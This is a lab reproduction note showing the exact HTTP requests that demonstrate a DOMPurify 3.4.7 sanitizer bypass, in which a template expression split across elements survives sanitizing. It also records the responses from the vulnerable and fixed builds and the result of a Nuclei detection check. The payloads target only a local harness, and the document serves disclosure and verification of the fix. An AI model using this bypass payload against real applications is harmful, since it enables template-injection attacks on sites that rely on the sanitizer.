# Exact requests used against the harness

All requests below were sent with `lab http` (HTTP/1.1) to the harness port.
`<port>` is the host port printed by `lab run h h-vuln --port 8080`.

## Vulnerable build (DOMPurify 3.4.7)

RETURN_DOM:

```
lab http POST http://127.0.0.1:<port>/sanitize -H 'Content-Type: text/plain' \
  --data '<p>x</p><template><x-a>$</x-a><x-b>{DOMPURIFY_TEMPLATE_BYPASS_7f3a}</x-b></template>'
```

Observed (200):

```json
{"mode":"return_dom","version":"3.4.7","input_length":84,"template_found":true,
 "template_text":"${DOMPURIFY_TEMPLATE_BYPASS_7f3a}",
 "template_nodes":["${DOMPURIFY_TEMPLATE_BYPASS_7f3a}"],
 "sanitized_html":"<p>x</p><template>${DOMPURIFY_TEMPLATE_BYPASS_7f3a}</template>"}
```

RETURN_DOM_FRAGMENT:

```
lab http POST 'http://127.0.0.1:<port>/sanitize?mode=return_dom_fragment' \
  -H 'Content-Type: text/plain' \
  --data '<p>x</p><template><x-a>$</x-a><x-b>{DOMPURIFY_TEMPLATE_BYPASS_7f3a}</x-b></template>'
```

Observed: `template_text` = `"${DOMPURIFY_TEMPLATE_BYPASS_7f3a}"`.

IN_PLACE:

```
lab http POST 'http://127.0.0.1:<port>/sanitize?mode=in_place' \
  -H 'Content-Type: text/plain' \
  --data '<template><x-a>$</x-a><x-b>{DOMPURIFY_TEMPLATE_BYPASS_7f3a}</x-b></template>'
```

Observed: `template_text` = `"${DOMPURIFY_TEMPLATE_BYPASS_7f3a}"`.

## Fixed build (DOMPurify 3.4.8)

Same three requests. Observed for each:

```json
{"template_found":true,"template_text":" ","template_nodes":[" "],
 "sanitized_html":"<p>x</p><template> </template>"}
```

(the expression is normalized and replaced by a single space).

## Nuclei reproduction

```
lab nuclei template.yaml http://127.0.0.1:<vuln-port>   -> MATCH ghsa-gvmj-g25r-r7wr-harness
lab nuclei template.yaml http://127.0.0.1:<fixed-port>  -> NO MATCH
```
